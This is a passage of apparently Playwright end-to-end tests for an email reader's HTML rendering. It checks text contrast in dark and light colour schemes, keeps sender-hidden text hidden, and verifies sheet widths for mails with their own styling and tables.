  for (const text of ["First", "Small print", "Black", "Pasted", "#7"]) expect(await contrast(page, text), text).toBeGreaterThanOrEqual(4.5);
  // Hidden on white by the sender, so not brought out here either.
  expect(await contrast(page, "hidden words")).toBeLessThan(1.5);
  await expect(reader(page).locator("iframe.r-frame")).not.toHaveAttribute("title");

  await page.emulateMedia({ colorScheme: "light" });
  await expect(root).toHaveAttribute("data-plain", "light");
  await expect(root).toHaveCSS("background-color", "rgb(255, 255, 255)");
  await expect(frame(page).getByText("Small print")).toHaveCSS("color", "rgb(85, 85, 85)");
});

test("mail with its own design keeps a white page that fits it", async ({ page }) => {
  await page.setViewportSize({ width: 1800, height: 900 });
  await page.emulateMedia({ colorScheme: "dark" });
  await openCustom(page, [{ html: `<div style="background:#f3efe6;color:#222"><p>Letter</p></div>` }]);
  await settled(page);
  const sheet = reader(page).locator(".r-html-scroll");
  await expect(sheet).toHaveAttribute("data-page");
  await expect(frame(page).locator("html")).not.toHaveAttribute("data-plain");
  await expect(frame(page).getByText("Letter")).toHaveCSS("color", "rgb(34, 34, 34)");
  const widths = await sheet.evaluate((el) => [el.getBoundingClientRect().width, el.querySelector("iframe")!.getBoundingClientRect().width, el.parentElement!.clientWidth]);
  expect(widths[0]).toBe(widths[1] + 24);
  expect(widths[0]).toBeLessThan(widths[2]);

  // A table lets the mail use the whole pane, but this one stops at 560.
  await openAgain(page, "Order 40-22871 has shipped");
  await expect(sheet).toHaveAttribute("data-page");
  // With 12 on each side, and up to one more for the border of the table.
  await expect.poll(() => sheet.evaluate((el) => Math.abs(el.getBoundingClientRect().width - 584))).toBeLessThanOrEqual(1);
  expect(await sheet.evaluate((el) => el.scrollWidth - el.clientWidth)).toBe(0);
});
